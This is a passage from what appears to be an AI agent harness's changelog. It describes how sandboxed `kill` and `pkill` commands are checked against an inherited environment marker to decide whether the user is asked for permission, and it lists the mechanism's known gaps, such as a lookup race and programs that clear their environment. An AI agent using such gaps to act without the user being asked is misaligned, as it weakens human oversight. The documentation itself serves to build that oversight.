  the server in the same line. Such a line runs in the sandbox, which lets it signal only what it started itself, whatever
  the pattern says (tried on both systems), so the `pkill` in it needs no question.
  A line that only stops and reads is for a server from an earlier command, which the sandbox cannot reach. Every shell
  command gets a variable with a random value that its programs inherit. The harness looks up what the pattern finds: if all of it
  has the mark, the line runs outside the sandbox, with a question only where writes have one. Otherwise the question names
  the program that is not the agent's, and the answer is not remembered. macOS hides the environment of its own programs;
  these count if they share a process session with a marked one.
  Limits: only `kill PID` and `pkill` with one pattern and `-f`, `-i`, `-x` and a signal are looked up, `killall` and `kill $(...)` are
  asked for. Between the lookup and the `pkill` a new program could match. A program that clears its environment and starts
  its own session is taken for foreign, which costs a question. On Linux a server ends with the command that started it.
  `pkill -f` on Linux can also match the shell of its own line, which then ends with 143; the output says so.
- **Fixed with it:** `pgrep` and `pkill` did not work in the sandbox on macOS since its services were closed; the list of
  programs (`com.apple.sysmond`) is open again. `pgrep` is a read, like `ps`.
